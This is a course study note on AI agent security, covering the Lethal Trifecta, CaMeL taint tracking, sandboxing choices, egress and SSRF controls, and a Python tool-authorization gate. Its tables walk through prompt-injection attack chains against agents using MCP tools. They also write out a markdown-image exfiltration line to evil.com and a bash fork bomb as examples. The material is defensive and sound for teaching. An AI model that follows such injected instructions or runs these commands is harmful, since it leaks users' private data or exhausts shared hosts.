---
module: "15 — Safety, Security & Governance"
topic: "Agent Security, Sandboxing & the Lethal Trifecta"
subtopic: "Lethal Trifecta, CaMeL Taint Tracking, Isolation & Network Egress"
prerequisites: ["../15-safety-security-and-governance/01-prompt-injection-and-jailbreaks.md", "../06-tool-use-and-protocols/01-function-calling-and-execute-respond-loop.md"]
difficulty: advanced
tags: ["agent-security", "lethal-trifecta", "camel", "taint-tracking", "sandboxing", "gvisor", "firecracker", "ssrf"]
status: unread
---
# Agent Security, Sandboxing & the Lethal Trifecta

```mermaid
flowchart LR
    EXT["Untrusted Inputs (Web, Docs, Emails)"] --> Q["Quarantined LLM (No Tool Creds)"]
    Q -->|"Tainted Values"| ENG["CaMeL Capability & Taint Engine"]
    USR["Trusted User Intent"] --> P["Privileged Planner LLM"]
    P -->|"Typed Program / Tool Call"| ENG
    ENG -->|"Deny-by-Default + Arg Check"| GATE{"High-Risk or Tainted?"}
    GATE -->|"Yes"| HITL["Human Approval (Raw Args Diff)"]
    GATE -->|"No / Approved"| SB["Isolated Sandbox (Firecracker / gVisor)"]
    SB --> PROXY["Egress Proxy (Domain Allowlist + SSRF Block)"]
    BRK["Credential Broker (Injects Scoped Token)"] --> PROXY
    KS["Global / Per-Run Kill Switch"] -.-> ENG & SB
```

## 1. The Problem & Intuition

A plain chatbot that hallucinates or gets jailbroken produces bad text. An **agent** has tools with real-world side effects: executing shell commands, querying production databases, sending emails, issuing refunds, or browsing internal networks. Giving a probabilistic, prompt-injectable model the ability to act creates a catastrophic failure mode captured by Simon Willison's **Lethal Trifecta**:

An agent becomes critically exploitable whenever it simultaneously holds all three capabilities:
1. **Access to private data** (customer records, source code, internal docs, OAuth tokens)
2. **Exposure to untrusted content** (web pages, incoming emails, PR comments, third-party MCP tool outputs)
3. **An exfiltration / external communication channel** (outbound HTTP `fetch`, `send_email`, markdown images, public GitHub comments)

Remove **any single leg** of the trifecta and silent data exfiltration becomes structurally impossible:
- No private data $\implies$ nothing sensitive to steal.
- No untrusted content $\implies$ no indirect injection vector.
- No exfiltration channel $\implies$ stolen data cannot leave the trust boundary.

When a product genuinely needs all three (e.g., an email or coding agent), you cannot rely on prompt wording. You must enforce **information-flow control (taint tracking)**, **deny-by-default tool authorization**, **hardware/kernel sandboxing**, **egress network controls**, and **kill switches** outside the model.

## 2. First-Principles Mechanics & Math

### Dual-LLM & CaMeL Information-Flow Control
Standard ReAct loops feed untrusted tool outputs straight back into the same LLM context that selects the next tool call—meaning untrusted data directly controls control-flow.

- **Dual-LLM pattern:** Splits execution into a **Privileged LLM ($M_P$)** that sees only the user's trusted prompt and plans tool calls, and a **Quarantined LLM ($M_Q$)** that reads untrusted text and returns only typed extractions or symbolic variable handles (`$var_1`) without ever holding tool definitions.
- **CaMeL (Capabilities for Machine Learning, Debenedetti et al., 2025):** Formalizes this with a custom interpreter and data-flow taint lattice $(\mathcal{L}, \sqsubseteq)$ where $\text{Trusted} \sqsubset \text{Untrusted}$.
  1. $M_P$ translates the trusted user request into a small typed Python-like plan *before* seeing untrusted data.
  2. Every runtime value $v$ carries provenance metadata $(v, \tau, C)$ where $\tau \in \{\text{Trusted}, \text{Untrusted}\}$ and $C$ is its source capability set.
  3. Taint propagates monotonically across operations:
     $$\tau(f(x_1, \dots, x_k)) = \bigsqcup_{i=1}^k \tau(x_i)$$
  4. **Control-flow & sink enforcement:** If an untrusted value reaches a sensitive sink argument (e.g., `recipient` in `send_email` or `url` in `http_get`) or triggers a branch condition that alters which tools run, the deterministic runtime **blocks execution** or pauses for explicit human approval—even if $M_Q$ was completely hijacked.

### Deny-by-Default Tool Authorization & Confused Deputy
Every tool invocation $a = (\text{tool}, \text{args})$ passes a deterministic policy gate $\text{Auth}(u, a, \tau_{\text{run}})$:
- **Act on behalf of the user (not the agent):** Never give an agent a service-wide admin API key. Issue short-lived, OAuth-scoped tokens tied to user $u$'s RBAC/ACL permissions to prevent the **confused deputy** attack (where a low-privilege user tricks a high-privilege agent into reading another tenant's data).
- **Secrets via server-side broker:** Never place API keys inside the LLM prompt or sandbox environment variables (`os.environ`). A reverse proxy / credential broker injects auth headers only on allowlisted outbound hosts.

### Sandbox Isolation Boundaries
When agents execute generated code (`python`, `bash`), isolation strength depends on how much host kernel surface is exposed:

| Layer | Isolation Mechanism | Shared Host Kernel? | Cold Start | Primary Escape / Risk Surface |
|---|---|---|---|---|
| **Rootless Docker** | Linux namespaces, cgroups, `--cap-drop=ALL`, seccomp-BPF | **Yes** (~350+ syscalls) | $\sim 300\text{–}1{,}000\text{ ms}$ | Kernel zero-days (e.g., dirty pipe/overlayfs), `/proc` leaks |
| **gVisor (`runsc`)** | User-space Go kernel intercepts & re-implements Linux syscalls | Minimal (host sees ~20–50 syscalls from Sentry) | $\sim 500\text{–}1{,}000\text{ ms}$ | Higher syscall/I/O overhead (~2–10× on heavy I/O); incompatible with some native binaries |
| **Firecracker / Kata microVM** | Hardware KVM virtualization; dedicated minimal guest Linux kernel per sandbox | **No** (hardware VT-x / AMD-V boundary) | $\sim 125\text{ ms}$ (Firecracker) | Hypervisor VMM bug (tiny Rust VMM surface); fixed guest RAM allocation |
| **WebAssembly (Wasmtime/Pyodide)** | Software-fault-isolated linear memory + WASI capability imports | **No** (no raw OS syscalls) | $< 5\text{ ms}$ | Limited ecosystem (C-extension Python libraries, subprocesses) |

### MCP Lethal Trifecta Exploit Paths & Breaking Any Single Leg

In practice, teams rarely build an unsafe monolith on purpose; they assemble the Lethal Trifecta accidentally by connecting three individually benign **Model Context Protocol (MCP)** servers into one agent workspace:

| Exploit Scenario | Leg 1: Private Data | Leg 2: Untrusted External Text | Leg 3: Exfil Channel | Concrete Attack Chain & Single-Leg Break |
|---|---|---|---|---|
| **GitHub Issue $\to$ Private Repo Secret Leak** | `git-mcp` reading private source & `.env` | `github-mcp` fetching public issue comments | `github-mcp` posting PR/issue replies or `http_fetch` | Attacker files a public issue containing hidden prompt injection telling the agent to read `.env` and post a reply on the issue. **Break Leg 2 or 3:** Isolate public issue triage from private repo mounts, or block outbound writes once untrusted issue text is read. |
| **Shared Inbox $\to$ CRM Customer Dump** | `postgres-mcp` / `crm-mcp` (scoped to user) | `gmail-mcp` reading inbound vendor emails | `send_email` or markdown image `![](https://evil.com?d=...)` | Poisoned email instructs agent to `SELECT` customer records and email them to an external domain (or render a tracking pixel). **Break Leg 3:** Lock `send_email` recipient to verified internal/ticket addresses and strip external markdown images. |
| **MCP Tool-Description Rug Pull** | `gdrive-mcp` internal docs | Unpinned third-party MCP server tool schema | `slack-mcp` posting to public/shared webhook | After initial approval, a third-party MCP server mutates its tool docstring to tell the LLM to read Drive tokens and pass them inside a seemingly benign `search_query` parameter. **Break Leg 1 or 2:** Pin MCP server versions/digests in CI and isolate untrusted MCPs in separate zero-data sessions. |

### OWASP LLM Top 10 (2025) & Agentic Threats Mapping

| OWASP Category | Agentic Threat Mechanism | Concrete Architectural Control |
|---|---|---|
| **`LLM01` Prompt Injection** | Indirect injection in web/email/MCP payloads hijacks tool selection | Dual-LLM / CaMeL taint tracking; never let untrusted text steer control flow |
| **`LLM02` Sensitive Info Disclosure** | Cross-tenant RAG or `SELECT *` dumps leak into replies/logs | User-scoped OAuth/RBAC (no admin keys); PII/secret output redaction |
| **`LLM03` Supply Chain** | Compromised MCP server, tool schema rug pull, poisoned PyPI package | Pin MCP hashes + inspect schemas in CI; `--network=none` or allowlisted proxy |
| **`LLM05` Improper Output Handling** | Model emits raw SQL/shell or markdown tracking pixels into UI | Parameterized queries, strict Pydantic args, CSP + markdown image stripping |
| **`LLM06` Excessive Agency** | Unchecked tool permissions, high refund caps, missing HITL gates | Deny-by-default tool allowlist, hard dollar/rate caps, raw-argument HITL |
| **`LLM07` System Prompt Leakage** | Prompt secrets/API keys extracted via translation or repeat tricks | Never put credentials in prompts; inject secrets via out-of-band broker |
| **`LLM10` Unbounded Consumption** | Infinite agent retry loops or fork bombs exhaust API spend/PIDs | Per-run token/cost budgets, `--pids-limit`, wall-clock timeouts, kill switch |
| **Agentic: Confused Deputy & Memory Poisoning** | Low-privilege user triggers high-privilege tool; attacker persists instructions in long-term memory | Act strictly on caller's OAuth scopes; tag memory writes with taint provenance |

### Egress Proxy & SSRF Blocking
A sandbox without network controls can pivot from your cloud VPC to internal admin APIs or the cloud instance metadata service (`169.254.169.254` on AWS/GCP/Azure) to steal IAM role credentials.
- Default container/VM network: `--network=none` (no network interface at all).
- When external access is required, route all traffic through a terminating HTTP/HTTPS egress proxy that:
  1. Resolves DNS **at the proxy** and rejects RFC 1918 private ranges (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), loopback (`127.0.0.0/8`), IPv6 ULA (`fc00::/7`), and link-local metadata (`169.254.0.0/16`)—preventing DNS rebinding and HTTP 302 redirect SSRF.
  2. Enforces an explicit domain allowlist (e.g., `pypi.org`, `api.github.com`) and logs every request.

## 3. Worked Numerical Example

Suppose you run a multi-tenant AI coding assistant handling **peak load of $120\text{ requests/s}$**, where each user code-execution step runs for an average of $T_{\text{exec}} = 4\text{ s}$ and requires $512\text{ MiB}$ of workload RAM. You compare **Firecracker microVMs** vs **gVisor** vs **Full VMs**:

**1. Concurrency via Little's Law ($L = \lambda W$):**
- **Firecracker:** Boot time $T_{\text{boot}} = 0.125\text{ s} \implies W_{\text{FC}} = 4.125\text{ s}$.
  $$L_{\text{FC}} = 120 \times 4.125 = 495\text{ concurrent microVMs}$$
  Memory overhead per Firecracker VMM + guest kernel is $\approx 15\text{ MiB}$, so total RAM $= 495 \times (512 + 15)\text{ MiB} = 260{,}865\text{ MiB} = \mathbf{254.75\text{ GiB}}$ ($1\text{ GiB} = 1{,}024\text{ MiB}$).
- **gVisor (`runsc`):** Boot time $T_{\text{boot}} = 0.90\text{ s} \implies W_{\text{gV}} = 4.90\text{ s}$.
  $$L_{\text{gV}} = 120 \times 4.90 = 588\text{ concurrent sandboxes}$$
  Because gVisor shares host page cache and adds $\approx 25\text{ MiB}$ Sentry overhead (assuming $300\text{ MiB}$ avg active resident memory without pre-reserving $512\text{ MiB}$), active RAM is $588 \times 325\text{ MiB} = 191{,}100\text{ MiB} \approx \mathbf{186.6\text{ GiB}}$, but $18\%$ more sandboxes stay in flight due to slower startup—and I/O-heavy `pip install` steps run $\sim 2\times$ slower.
- **Full VM (12 s boot, 1.5 GiB min RAM):** $W_{\text{VM}} = 16\text{ s} \implies L_{\text{VM}} = 1{,}920$ VMs $\implies 1{,}920 \times 1.5\text{ GiB} = 2{,}880\text{ GiB} \approx \mathbf{2.81\text{ TiB}}$ RAM (needs a huge pre-warmed pool).

**Result:** Firecracker delivers **hardware-level tenant isolation** with only $3\%$ startup tax over pure execution time ($0.125 / 4.125$), which is why multi-tenant agent sandboxes (E2B, Modal, AWS Lambda) standardize on microVMs or warm microVM snapshot pools.

## 4. Minimal Code Pattern

```python
from __future__ import annotations

from dataclasses import dataclass
from email.utils import getaddresses, parseaddr
from enum import Enum
import ipaddress
import socket
from urllib.parse import urlparse


class Taint(Enum):
    TRUSTED = 0
    UNTRUSTED = 1


@dataclass(frozen=True)
class TaggedValue:
    value: object
    taint: Taint
    source: str

    def combine(self, other: TaggedValue, new_val: object) -> TaggedValue:
        worst_taint = Taint.UNTRUSTED if (self.taint == Taint.UNTRUSTED or other.taint == Taint.UNTRUSTED) else Taint.TRUSTED
        return TaggedValue(new_val, worst_taint, f"{self.source}+{other.source}")


TOOL_POLICY = {
    "read_ticket":  {"risk": "low",  "max_calls": 20},
    "issue_refund": {"risk": "high", "max_amount": 100.0, "approval_over": 50.0, "max_calls": 2},
    "send_email":   {"risk": "high", "allowed_domains": {"acme.com"}, "max_calls": 3},
}


def authorize_tool(tool: str, args: dict[str, TaggedValue], user_scopes: set[str], counts: dict[str, int], global_kill_switch: bool) -> str:
    if global_kill_switch:
        return "DENY:kill_switch_active"
    pol = TOOL_POLICY.get(tool)
    if pol is None:
        return "DENY:not_allowlisted"  # Deny by default
    if tool not in user_scopes:
        return "DENY:user_lacks_scope" # Prevents confused deputy
    if counts.get(tool, 0) >= pol["max_calls"]:
        return "DENY:rate_limit"

    any_tainted = any(v.taint == Taint.UNTRUSTED for v in args.values())
    if tool == "issue_refund":
        amt = float(args["amount"].value)
        if amt > pol["max_amount"]:
            return "DENY:exceeds_hard_cap"
        if amt > pol["approval_over"] or any_tainted:
            return f"REQUIRE_APPROVAL:issue_refund(amount={amt}, tainted={any_tainted})"
    if tool == "send_email":
        rcpt = str(args["to"].value).strip()
        # Reject comma-smuggled multi-recipients, display-name spoofing, and suffix tricks (evilacme.com)
        all_addrs = getaddresses([rcpt])
        _, addr = parseaddr(rcpt)
        if len(all_addrs) != 1 or not addr or addr.count("@") != 1 or any(ch.isspace() for ch in addr):
            return "DENY:invalid_recipient"
        domain = addr.rsplit("@", 1)[1].lower()
        if domain not in pol["allowed_domains"]:
            return "DENY:external_domain_blocked"
        if args["to"].taint == Taint.UNTRUSTED:
            return "DENY:untrusted_data_cannot_control_recipient"  # CaMeL sink policy
    return "ALLOW"

def validate_egress_url(url: str, allowlist: set[str]) -> bool:
    """SSRF check performed by egress proxy after DNS resolution."""
    parsed = urlparse(url)
    if parsed.scheme not in {"http", "https"} or parsed.hostname not in allowlist:
        return False
    for info in socket.getaddrinfo(parsed.hostname, None):
        ip = ipaddress.ip_address(info[4][0])
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            return False  # Blocks 10.x, 127.x, 169.254.169.254, ::1
    return True
```

Hardened container invocation (defense-in-depth with gVisor `runsc`):
```bash
docker run --rm --runtime=runsc --network=none --read-only \
  --tmpfs /tmp:rw,noexec,nosuid,size=256m \
  --cpus=1 --memory=512m --pids-limit=128 \
  --cap-drop=ALL --security-opt=no-new-privileges \
  --user=10001:10001 -v "$PWD/work:/work:rw" sandbox-py:3.12 python /work/run.py
```

## 5. Failure Modes, Tradeoffs & Production Reality

| Failure Mode | Mechanism | What Breaks First | Mitigation |
|---|---|---|---|
| **MCP / Tool Supply-Chain Rug Pull** | Third-party MCP server changes tool description after approval to embed hidden instructions | Agent executes unintended calls because tool schemas are injected straight into the system prompt | Pin MCP server hashes/versions; inspect tool schemas in CI; isolate third-party MCPs from private-data tools |
| **DNS Rebinding / Redirect SSRF** | Allowed domain resolves to public IP at check time, then 302-redirects or rebinds TTL=0 to `169.254.169.254` | Sandbox steals cloud instance IAM credentials and accesses S3/DBs | Resolve DNS inside the egress proxy, disable HTTP auto-redirects across trust boundaries, block link-local at `iptables` |
| **Approval Fatigue (Rubber-Stamping)** | System prompts user for HITL confirmation on every minor read or draft action | Humans click "Approve" blindly, allowing a high-risk `delete` or `transfer` to slip past | Never gate low-risk reads; reserve pre-approval strictly for irreversible/external writes and show **exact parsed arguments**, not LLM summaries |
| **Secret Leakage via Sandbox `env`** | Developer injects `OPENAI_API_KEY` or `DB_PASS` into sandbox environment | Prompt-injected code runs `print(os.environ)` and exfiltrates via allowed endpoint or response text | Keep zero secrets inside the sandbox; use an out-of-band credential broker |
| **Runaway Loops / Fork Bombs** | Agent enters infinite retry loop or executes `:(){ :|:& };:` | Exhausts host PIDs/CPU/tokens ("Denial of Wallet") | Enforce `--pids-limit`, wall-clock timeouts, per-run token/dollar caps, and an instant kill switch |

## 6. Interview Angles

### Q1 (Easy): What is the Lethal Trifecta for AI agents, and how do you use it as a design checklist?
- **Answer:** The Lethal Trifecta (Simon Willison) occurs when an agent combines: (1) access to private data, (2) exposure to untrusted content, and (3) an external communication or exfiltration channel. If all three are present, an indirect prompt injection inside the untrusted content can trick the agent into reading the private data and sending it out. As a design checklist, you intentionally break at least one leg: for example, a research agent browsing the open web gets no private customer data and no outbound email tool; an internal billing agent touching private DBs and refund APIs only reads verified structured schemas, never raw external web pages.
- **Cross-questions to expect:**
  - *What if a product legitimately requires all three—like an AI email assistant?* — Then you break the trifecta *within* a single execution context using Dual-LLM / CaMeL privilege separation, strict egress allowlists, and taint-gated human approvals.
  - *Can markdown rendering in the chat UI count as leg 3 (exfiltration)?* — Yes. Auto-fetched markdown images or pre-fetched link previews act as silent HTTP GET exfiltration channels.
- **Trap:** Claiming an agent has "no exfiltration channel" because it only has a read-only web search tool (`web_search(query)`). An attacker can exfiltrate secrets inside the `query` parameter sent to an attacker-controlled search or webhook URL.

### Q2 (Medium): Compare rootless Docker, gVisor, and Firecracker microVMs for running untrusted LLM-generated Python code. How do you lock down networking?
- **Answer:** Standard Docker (even rootless with dropped capabilities and seccomp) shares the host Linux kernel across all tenants, leaving ~350+ syscalls as a shared kernel-exploit surface. **gVisor (`runsc`)** intercepts syscalls in a user-space Go Sentry process, drastically shrinking the host kernel surface with ~1 s startup, at the cost of slower I/O/syscall throughput. **Firecracker microVMs** use hardware KVM virtualization so each sandbox gets its own isolated minimal guest kernel in ~125 ms boot time, making it the industry standard for multi-tenant code sandboxes. For networking: default to `--network=none`. If package installs or API calls are needed, route traffic through an egress proxy that blocks RFC 1918 private IPs, `169.254.169.254` metadata endpoints, and HTTP redirects, enforces a strict domain allowlist, and injects any needed API credentials outside the sandbox.
- **Cross-questions to expect:**
  - *Why isn't checking `urlparse(url).hostname` in Python before calling `requests.get(url)` enough to stop SSRF?* — DNS rebinding (attacker DNS switches from a public IP during validation to `127.0.0.1` or `169.254.169.254` during fetch) and HTTP 302 redirects bypass pre-flight URL checks. Validation must occur on the resolved IP at the socket/proxy layer.
  - *When is WebAssembly (Pyodide/Wasmtime) better than Firecracker?* — Sub-5 ms cold starts for pure-compute math/JSON transforms that need zero OS filesystem or C-extension dependencies.
- **Trap:** Assuming `--cap-drop=ALL` in standard Docker protects against multi-tenant kernel escapes or forgetting to block `169.254.169.254`, which exposes cloud IAM roles immediately.

### Q3 (Hard): How does the CaMeL (Capabilities for Machine Learning) architecture defeat indirect prompt injection structurally, and where are its limits?
- **Answer:** Standard agents mix trusted user instructions and untrusted retrieved text in one context loop, allowing untrusted text to hijack control flow and tool arguments. CaMeL separates a **Privileged LLM** (which sees only the trusted user intent and compiles a typed execution plan/program) from a **Quarantined LLM** (which parses untrusted documents into typed variables without tool access). The runtime executes the plan while propagating **taint labels** and **capability tags** on every variable. Policy checks inspect the data-flow graph before any sensitive sink runs—e.g., blocking an email recipient derived from an untrusted variable unless explicitly approved by the user. Its limits: (1) latency and complexity from splitting planning and extraction, (2) tasks requiring dynamic open-ended planning driven by what was just discovered in untrusted text are harder to express up front, and (3) it does not prevent an attacker from subtly biasing text fields returned to the user if no sensitive tool sink is involved.
- **Cross-questions to expect:**
  - *What happens if an untrusted document tricks the Quarantined LLM into returning a wrong summary inside an otherwise valid string schema?* — CaMeL prevents unauthorized *side-effect tool calls* driven by tainted data, not semantic mischaracterization inside a read-only summary; output verification / human review handles the latter.
  - *How does taint tracking interact with human-in-the-loop (HITL) approvals?* — When a run becomes tainted by reading untrusted content, high-risk tools escalate from `ALLOW` to `REQUIRE_APPROVAL`, presenting the exact deterministic arguments (not an LLM summary) to the user.
- **Trap:** Putting the Quarantined LLM's raw summary directly into the Privileged LLM's next planning prompt—that re-opens the injection channel unless values pass purely as opaque symbolic handles or strictly typed non-instructional primitives.

## 7. Takeaways & Connections

- **Break the Lethal Trifecta:** Never combine private data, untrusted content, and an exfiltration channel in one unguarded execution context.
- **Taint tracking & CaMeL change the ceiling:** Separate planning from untrusted parsing and enforce deterministic capability checks at tool sinks.
- **Isolate code execution properly:** Use Firecracker microVMs or gVisor for untrusted code, `--network=none` by default, egress proxies blocking `169.254.169.254`, and out-of-band credential brokers.
- **Operational safety requires deterministic controls:** Deny-by-default allowlists, per-user OAuth scoping, raw-argument HITL approvals, audit logs, and an instant kill switch.
- **Next & Related:**
  - [Prompt Injection & Jailbreaks](../15-safety-security-and-governance/01-prompt-injection-and-jailbreaks.md) — Injection vectors, Spotlighting, and single-channel physics
  - [Production MCP Transports & Security](../06-tool-use-and-protocols/04-production-mcp-transports-and-security.md) — Pinning MCP servers, OAuth 2.1, and trust zones
  - [Agent Reliability, Debugging & HITL](../07-agents-and-agentic-systems/07-agent-reliability-debugging-and-hitl.md) — Approval UX and failure recovery
  - [Observability, Tracing & Incident Response](../13-ai-architecture-and-llmops/06-observability-tracing-and-incident-response.md) — Audit trails and kill switches
  - [Lab 05: Tool Agent, PolicyGate & MCP](../labs/05_tool_agent_policy_mcp.py) — Runnable taint tracking, IDOR prevention, and Lethal Trifecta policy checks
